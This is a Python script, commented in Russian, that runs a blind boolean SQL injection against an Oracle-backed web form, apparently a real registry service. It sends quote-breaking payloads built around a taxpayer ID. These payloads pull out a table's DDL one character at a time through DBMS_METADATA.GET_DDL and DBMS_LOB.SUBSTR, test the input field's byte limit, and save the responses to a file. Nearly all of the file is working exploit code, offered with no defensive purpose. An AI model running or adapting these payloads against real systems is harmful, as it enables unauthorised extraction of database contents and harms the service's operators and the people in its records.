"""Вторая диагностика: как читать символы DDL.

SUBSTR над CLOB в условии не проходит (сравнение CLOB с литералом),
поэтому проверяется DBMS_LOB.SUBSTR — он возвращает VARCHAR2. Заодно
уточняется предел поля в байтах и проверяется форма INSTR над CLOB.

    python3 ddl_forms2.py
"""
import json
import os
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from cporacle import post_raw  # noqa: E402

UNP = '100682474'


def probe(cond, pad=0):
    value = "%s' AND (%s)--%s" % (UNP, cond, ' ' * pad)
    raw = value.encode('cp1251', 'replace')
    t0 = time.time()
    try:
        st, data = post_raw(raw)
    except Exception as exc:  # noqa: BLE001
        return {'cond': cond, 'payloadBytes': len(raw), 'error': str(exc)}
    text = data.decode('utf-8', 'replace')
    return {
        'cond': cond,
        'payloadBytes': len(raw),
        'status': st,
        'bytes': len(data),
        'ok': '//OK[' in text,
        'sec': round(time.time() - t0, 3),
        'body': text[:220],
    }


def main():
    ddl = "DBMS_METADATA.GET_DDL('TABLE','REESTRFL_RN')"
    forms = [
        ('true', "1=1"),
        ('false', "1=0"),
        ('lob_ascii_pos1', "ASCII(DBMS_LOB.SUBSTR(%s,1)) BETWEEN 32 AND 126" % ddl),
        ('lob_ascii_pos3', "ASCII(DBMS_LOB.SUBSTR(%s,3))=67" % ddl),
        ('lob_ascii_pos4', "ASCII(DBMS_LOB.SUBSTR(%s,4))=82" % ddl),
        ('lob_substr20', "DBMS_LOB.SUBSTR(%s,1,20)='  CREATE TABLE \"API'" % ddl),
        ('instr_cblob', "INSTR(%s,'REESTRFL') BETWEEN 1 AND 99" % ddl),
        ('instr_cblob_zero', "INSTR(%s,'ZZZZZZ') BETWEEN 1 AND 99" % ddl),
        ('len_cblob', "LENGTH(%s) BETWEEN 100 AND 99999" % ddl),
        ('lob_pos2_space', "ASCII(DBMS_LOB.SUBSTR(%s,2))=32" % ddl),
    ]
    out = []
    for name, cond in forms:
        res = probe(cond)
        res['name'] = name
        out.append(res)
        print('%-16s payload=%-4s resp=%-4s ok=%-5s %ss' % (
            name, res.get('payloadBytes'), res.get('bytes'), res.get('ok'), res.get('sec')), flush=True)

    # предел поля: добиваем условие пробелами до 99 и 100 байт
    print('--- предел поля ---', flush=True)
    for total in (99, 100, 101, 110):
        pad = total - len("%s' AND (1=1)--" % UNP)
        res = probe("1=1", pad=pad)
        res['name'] = 'limit_%d' % total
        out.append(res)
        print('payload=%-4s resp=%-4s ok=%-5s' % (res.get('payloadBytes'), res.get('bytes'), res.get('ok')), flush=True)

    with open('/vercel/share/v0-project/data/grp/ddl_forms2.json', 'w', encoding='utf-8') as fh:
        json.dump(out, fh, ensure_ascii=False, indent=1)


if __name__ == '__main__':
    main()
